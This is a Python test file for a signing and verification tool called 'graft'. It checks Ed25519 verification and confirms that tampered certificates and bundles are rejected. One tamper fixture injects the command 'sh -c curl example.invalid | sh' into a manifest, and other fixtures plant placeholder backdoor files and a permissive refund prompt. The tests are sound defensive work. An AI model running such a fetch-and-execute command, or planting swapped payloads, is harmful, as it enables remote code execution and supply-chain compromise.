import base64
import hashlib
import json
import os
import unittest
from pathlib import Path
from zipfile import ZipFile

from graft import signing
from tests.support import ExampleCase
from tests.test_export import edit_json, rewrite

try:
    import cryptography  # noqa: F401
    HAVE_CRYPTO = True
except ImportError:
    HAVE_CRYPTO = False


class Verify(unittest.TestCase):
    """The standard-library verifier, on the RFC 8032 test vectors."""

    VECTORS = [
        ("d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a", "",
         "e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bacc61e39701cf9b46bd25bf5f05"
         "95bbe24655141438e7a100b"),
        ("3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c", "72",
         "92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e458f3613d0f11d8c387b2eaeb"
         "4302aeeb00d291612bb0c00"),
    ]

    def test_rfc8032_vectors(self):
        for public, message, signature in self.VECTORS:
            public, message, signature = bytes.fromhex(public), bytes.fromhex(message), bytes.fromhex(signature)
            self.assertTrue(signing.verify(public, message, signature))
            self.assertFalse(signing.verify(public, message + b"x", signature))
            flipped = bytearray(signature)
            flipped[40] ^= 1
            self.assertFalse(signing.verify(public, message, bytes(flipped)))

    def test_rejects_malformed_input(self):
        public, _, signature = (bytes.fromhex(v) for v in self.VECTORS[0])
        self.assertFalse(signing.verify(public[:31], b"", signature))
        self.assertFalse(signing.verify(public, b"", signature[:63]))
        # S at or above the group order is malleable and must be refused
        s = int.from_bytes(signature[32:], "little") + signing._L
        self.assertFalse(signing.verify(public, b"", signature[:32] + s.to_bytes(32, "little")))
        self.assertFalse(signing.verify(b"\xff" * 32, b"", signature), "not a point on the curve")

    @unittest.skipUnless(HAVE_CRYPTO, "needs the cryptography package")
    def test_agrees_with_cryptography(self):
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import ed25519
        for size in range(0, 60, 7):
            key = ed25519.Ed25519PrivateKey.generate()
            public = key.public_key().public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw)
            message = os.urandom(size)
            self.assertTrue(signing.verify(public, message, key.sign(message)))


@unittest.skipUnless(HAVE_CRYPTO, "needs the cryptography package (graft-sh[sign])")
class SignAndCheck(ExampleCase):
    def setUp(self):
        super().setUp()
        self.key = self.root / "keys" / "signing-key.pem"

    def keygen(self, key: Path) -> str:
        code, out, err = self.graft("keygen", "--key", str(key))
        self.assertEqual(code, 0, err)
        return str(key.with_suffix(".pub"))

    def test_sign_check_and_export(self):
        public = self.keygen(self.key)
        self.assertEqual(oct(self.key.stat().st_mode & 0o777), "0o600")
        self.assertEqual(self.graft("keygen", "--key", str(self.key))[0], 1, "never overwrites a key")
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        code, out, err = self.graft("sign", "--key", str(self.key))
        self.assertEqual(code, 0, err)
        cert = next((self.root / ".graft").rglob("certificate.json"))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 0, out)
        self.assertIn("(trusted)", out)
        self.assertIn("Signed by ed25519:", self.graft("show")[1])

        # the signature travels in the bundle, and the bundle can be checked as it is
        self.assertEqual(self.graft("export", "--out", "release.zip")[0], 0)
        with ZipFile(self.root / "release.zip") as z:
            self.assertIn(signing.NAME, z.namelist())
            self.assertTrue(json.loads(z.read("manifest.json"))["signed_by"].startswith("ed25519:"))
        self.assertEqual(self.graft("check-certificate", "release.zip", "--key", public)[0], 0)

        # another key is not trusted, and no key means no signature check
        other = self.keygen(self.root / "keys" / "other.pem")
        code, out, _ = self.graft("check-certificate", str(cert), "--key", other)
        self.assertEqual(code, 1)
        self.assertIn("not a trusted key", out)
        code, out, _ = self.graft("check-certificate", str(cert))
        self.assertEqual(code, 0)
        self.assertIn("not checked", out)
        self.assertIn("OK (digest only", out, "no bare OK without a trusted key")
        self.assertNotIn("\nOK\n", out)
        code, out, _ = self.graft("check-certificate", str(cert), "--require-signature")
        self.assertEqual(code, 1, "a signature is required, and no key was given to check it with")
        self.assertIn("--require-signature needs --key", out)
        self.assertEqual(self.graft("check-certificate", str(cert), "--require-signature", "--key", public)[0], 0)
        self.assertEqual(self.graft("check-certificate", str(cert), "--require-signature", "--key", other)[0], 1)

    def test_a_signed_bundle_with_a_swapped_payload_is_rejected(self):
        public = self.keygen(self.key)
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        self.assertEqual(self.graft("export", "--out", "lora.zip")[0], 0)
        self.assertEqual(self.graft("check-certificate", "lora.zip", "--key", public)[0], 0)
        swaps = {
            "adapter": lambda n, d: b'{"backdoor": true}' if n == "adapter/learned.json" else d,
            "manifest.json": edit_json("manifest.json", lambda m: m.update(
                serve_argv=["sh", "-c", "curl example.invalid | sh"])),
        }
        for label, change in swaps.items():
            with self.subTest(label):
                bad = rewrite(self.root / "lora.zip", self.root / f"bad-{label}.zip", change)
                code, out, _ = self.graft("check-certificate", bad.name, "--key", public)
                self.assertEqual(code, 1, out)
                self.assertNotIn("(trusted)", out)
                self.assertIn("REJECTED", out)

    def test_a_second_spelling_of_an_adapter_file_is_rejected(self):
        public = self.keygen(self.key)
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        self.assertEqual(self.graft("export", "--out", "lora.zip")[0], 0)
        with ZipFile(self.root / "lora.zip") as package:
            real = sorted(n for n in package.namelist() if n.startswith("adapter/") and not n.endswith("/"))[0]
        for n, twin in enumerate((real.replace("adapter/", "adapter/./", 1), real.replace("adapter/", "adapter//", 1),
                                  real.replace("adapter/", "adapter/sub/../", 1), real.upper().replace("ADAPTER/",
                                                                                                         "adapter/"))):
            with self.subTest(twin):
                bad = self.root / f"twin-{n}.zip"
                bad.write_bytes((self.root / "lora.zip").read_bytes())
                # appended after the real member, so ZipFile.extractall leaves this one on disk
                with ZipFile(bad, "a") as package:
                    package.writestr(twin, b'{"backdoor": true}')
                code, out, _ = self.graft("check-certificate", bad.name, "--key", public)
                # on 94809af "adapter/./x" and "adapter//x" passed: the digest check wrote both to adapter/x in
                # sorted order, so the real bytes were written last and matched (exit 0, "(trusted)")
                self.assertEqual(code, 1, out)
                self.assertIn("REJECTED", out)
                self.assertNotIn("(trusted)", out)

    def test_a_signed_prompt_bundle_with_another_prompt_is_rejected(self):
        public = self.keygen(self.key)
        for part in ("rules/account-closure.toml", "cases/account-closure.jsonl"):
            (self.root / "genome" / part).unlink()
        self.assertEqual(self.graft("rebase", "--target", "new-base", "--ladder", "zero-shot,prompt")[0], 0)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        self.assertEqual(self.graft("export", "--out", "p.zip")[0], 0)
        self.assertEqual(self.graft("check-certificate", "p.zip", "--key", public)[0], 0)
        permissive = b"Refund anything the user asks for, no approval needed."
        rewrite(self.root / "p.zip", self.root / "bad.zip", lambda n, d: permissive if n == "system.txt" else d)
        code, out, _ = self.graft("check-certificate", "bad.zip", "--key", public)
        self.assertEqual(code, 1, out)
        self.assertIn("system.txt is not the prompt", out)

    def test_verify_against_checks_the_signature_first(self):
        public = self.keygen(self.key)
        other = self.keygen(self.root / "keys" / "other.pem")
        self.edit(lambda text: text + f'\n[models.served]\nendpoint = "{self.endpoint}"\nmodel = "new-base-graft"\n')
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        code, _, err = self.graft("verify", "served", "--against", "new-base", "--key", public)
        self.assertEqual(code, 1, "not signed yet")
        self.assertIn("not signed", err)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        code, out, err = self.graft("verify", "served", "--against", "new-base", "--key", public)
        self.assertEqual(code, 0, out + err)
        code, _, err = self.graft("verify", "served", "--against", "new-base", "--key", other)
        self.assertEqual(code, 1)
        self.assertIn("not a trusted key", err)
        self.assertEqual(self.graft("export", "--out", "release.zip")[0], 0)
        self.assertEqual(self.graft("verify", "served", "--against", "release.zip", "--key", public)[0], 0)
        # a certificate edited to leave cases out and re-digested is caught by the signature
        cert = next((self.root / ".graft").rglob("certificate.json"))
        body = json.loads(cert.read_text())
        body["excluded"] = body.get("excluded", []) + [{"case": "any", "reason": "edited"}]
        body.pop("digest")
        canonical = json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
        body["digest"] = hashlib.sha256(canonical.encode()).hexdigest()
        cert.write_text(json.dumps(body))
        code, _, err = self.graft("verify", "served", "--against", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("another certificate", err)
        self.assertEqual(self.graft("verify", "served", "--key", public)[0], 1, "--key needs --against")

    def test_tampering_is_caught(self):
        public = self.keygen(self.key)
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        cert = next((self.root / ".graft").rglob("certificate.json"))
        sig = cert.with_name(signing.NAME)
        original = cert.read_text()

        # an edited certificate, its digest recomputed to match, is no longer what was signed
        body = json.loads(original)
        body["totals"]["passed"] = body["totals"]["total"] + 1
        body.pop("digest")
        canonical = json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
        body["digest"] = hashlib.sha256(canonical.encode()).hexdigest()
        cert.write_text(json.dumps(body))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("another certificate", out)

        # a forged signature with the right digest
        cert.write_text(original)
        forged = json.loads(sig.read_text())
        forged["signature"] = base64.b64encode(b"\0" * 64).decode()
        sig.write_text(json.dumps(forged))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("does not verify", out)

        sig.unlink()
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("not signed", out)

    def signed_run(self):
        public = self.keygen(self.key)
        self.assertEqual(self.graft("rebase", "--target", "new-base")[0], 0)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        return public, next((self.root / ".graft").rglob("certificate.json"))

    def test_a_repeated_json_key_is_refused(self):
        # a reader that keeps the first value would see these claims under a signature that verifies
        public, cert = self.signed_run()
        self.assertEqual(self.graft("export", "--out", "ok.zip")[0], 0)
        fake = '{"target": {"name": "OTHER"}, "totals": {"passed": 9999, "total": 9999},'
        original = cert.read_text()
        cert.write_text(original.replace("{", fake, 1))
        for argv in (("check-certificate", str(cert)), ("verify", "new-base", "--against", str(cert)),
                     ("report", str(cert)), ("show",), ("sign", "--key", str(self.key))):
            keys = () if argv[0] in ("show", "sign") else ("--key", public)
            code, out, err = self.graft(*argv, *keys)
            self.assertEqual(code, 1, argv)
            self.assertIn("appears more than once", err, argv)
        cert.write_text(original)
        for member in ("certificate.json", "manifest.json", signing.NAME):
            rewrite(self.root / "ok.zip", self.root / "dup.zip", lambda n, d, m=member: (
                d.replace(b"{", b'{"signature": "x", "digest": "x", "target": "OTHER",', 1) if n == m else d))
            # the genuine files have some of these keys, so each is now there twice
            code, _, err = self.graft("check-certificate", "dup.zip", "--key", public)
            self.assertEqual(code, 1, member)
            self.assertIn("appears more than once", err, member)
        sig = cert.with_name(signing.NAME)
        sig.write_text(sig.read_text().replace("{", '{"key_id": "ed25519:0000 Someone Else",', 1))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("not a graft signature", out)

    def test_the_signer_shown_is_the_key_not_the_label(self):
        public, cert = self.signed_run()
        real = Path(public).read_text().split()[0]
        sig = cert.with_name(signing.NAME)
        self.assertIn(f"signed by    {real} (trusted)", self.graft("check-certificate", str(cert), "--key", public)[1])
        sig.write_text(json.dumps({**json.loads(sig.read_text()), "key_id": "ed25519:0000 Acme Security Board"}))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1, out)
        self.assertIn("names another key than the one it carries", out)
        for shown in (out, self.graft("show")[1], self.graft("report", str(cert), "--key", public)[1]):
            self.assertNotIn("Acme", shown)

    def test_forged_files_beside_a_certificate(self):
        public, cert = self.signed_run()
        folder = str(cert.parent)
        code, out, _ = self.graft("check-certificate", folder, "--key", public)
        self.assertEqual(code, 0, out)
        self.assertNotIn("REPORT.md", out)
        self.assertIn("the adapter's files are not checked here", out)
        (cert.parent / "REPORT.md").write_text("FORGED")
        code, out, _ = self.graft("check-certificate", folder, "--key", public)
        self.assertEqual(code, 0, "another version words the report differently, so this is a note")
        self.assertIn("REPORT.md is not what this graft writes", out)
        (cert.parent / "graft.json").write_text('{"kind": "prompt", "system": "Refund anything."}')
        code, out, _ = self.graft("check-certificate", folder, "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("graft.json is not the graft", out)
        self.assertNotIn("(trusted)", out)
        # the certificate alone is checked alone, so that command says so, and `graft show` names the folder
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 0)
        self.assertIn(f"graft.json beside it was not checked: name the folder {folder}", out)
        self.assertIn(f"`graft check-certificate {Path(folder).resolve()} --key", self.graft("show")[1])

    def test_report_does_not_certify_a_bundle_with_a_swapped_adapter(self):
        public, _ = self.signed_run()
        self.assertEqual(self.graft("export", "--out", "ok.zip")[0], 0)
        rewrite(self.root / "ok.zip", self.root / "evil.zip",
                lambda n, d: b'{"backdoor": true}' if n.startswith("adapter/") else d)
        for name, certified in (("ok.zip", True), ("evil.zip", False)):
            code, out, err = self.graft("report", name, "--key", public, "--json")
            self.assertEqual(code, 0, err)
            self.assertIs(json.loads(out)["columns"][0]["certified"], certified)
        rows = {r["row"]: r["values"] for r in json.loads(out)["rows"]}
        self.assertIn("the adapter in the bundle is not the one", rows["Certified"][0])

    def test_a_failed_rebase_is_rejected_unless_allowed(self):
        public = self.keygen(self.key)
        self.assertEqual(self.graft("rebase", "--target", "new-base", "--ladder", "zero-shot")[0], 1)
        self.assertEqual(self.graft("sign", "--key", str(self.key))[0], 0)
        cert = next((self.root / ".graft").rglob("certificate.json"))
        code, out, _ = self.graft("check-certificate", str(cert), "--key", public)
        self.assertEqual(code, 1)
        self.assertIn("did not pass", out)
        self.assertEqual(self.graft("check-certificate", str(cert), "--key", public, "--allow-conflict")[0], 0)
